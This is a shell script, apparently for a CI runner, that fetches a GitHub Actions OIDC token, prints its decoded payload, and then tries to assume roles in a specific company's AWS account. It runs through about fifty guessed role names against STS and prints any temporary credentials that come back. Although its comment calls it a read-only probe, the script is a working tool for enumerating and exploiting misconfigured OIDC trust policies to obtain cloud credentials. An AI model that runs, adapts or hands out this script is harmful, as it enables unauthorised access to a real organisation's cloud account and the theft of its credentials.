#!/bin/sh
# Read-only OIDC probe v3: exhaust role-name candidates in Ripple's AWS account.
set +e
[ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ] && { echo "NO_OIDC_ENV"; exit 0; }

R=$(curl -sS --max-time 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
    "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com")
J=$(printf '%s' "$R" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
echo "jwt_len=${#J}"

# decode JWT payload (middle segment) without external deps
P=$(printf '%s' "$J" | cut -d. -f2)
PAD=$(( (4 - ${#P} % 4) % 4 ))
P="$P$(printf '=%.0s' $(seq 1 $PAD))"
echo "--- JWT payload ---"
printf '%s' "$P" | tr '_-' '/+' | base64 -d 2>/dev/null; echo

try() {
  OUT=$(curl -sS --max-time 15 "https://sts.amazonaws.com/" \
    --data-urlencode "Action=AssumeRoleWithWebIdentity" \
    --data-urlencode "Version=2011-06-15" --data-urlencode "RoleSessionName=probe" \
    --data-urlencode "WebIdentityToken=$J" --data-urlencode "RoleArn=$1")
  CODE=$(printf '%s' "$OUT" | sed -n 's:.*<Code>\([^<]*\)</Code>.*:\1:p')
  echo "$1 => ${CODE:-OK}"
  [ "${CODE:-OK}" = "OK" ] && printf '%s\n' "$OUT" | sed 's/></>\n</g'
}

A=152948228723
for ROLE in \
  contract-tests ci-contract-tests contract-tests-ci github-actions-oidc gh-actions-oidc \
  kms-contract-test kms-contract-test-role contract-test contractTest ContractTest \
  ContractTestRole AWSContractTestRole AWSContractRole contract_test_role \
  simpleXRPL-ci simplexrpl-ci simpleXRPL-cicd simpleXRPL-github-actions simpleXRPL-role \
  simpleXRPL-oidc xrpl-contract-tests xrpl-ci rippled-contract-tests \
  ripple-contract-tests ripple-ci github-actions-role github-oidc-role \
  ci-oidc ci-role cicd deploy-role github github-actions-kms kms-gha-role \
  contract-tests-gha-role gha-contract-tests gha-kms contracttests \
  contract-tests-aws aws-contract-tests aws-contract-test-role SimpleXRPLContractTests \
  simpleXRPLEngineeringContractTests ripple-oss-contract-tests ripple-simpleXRPL-contract-tests \
  github-actions-simpleXRPL-contract-tests ; do
  try "arn:aws:iam::${A}:role/${ROLE}"
done

echo "--- control: bogus account 000000000000 / role foo ---"
try "arn:aws:iam::000000000000:role/foo"
echo "########## DONE ##########"
exit 0
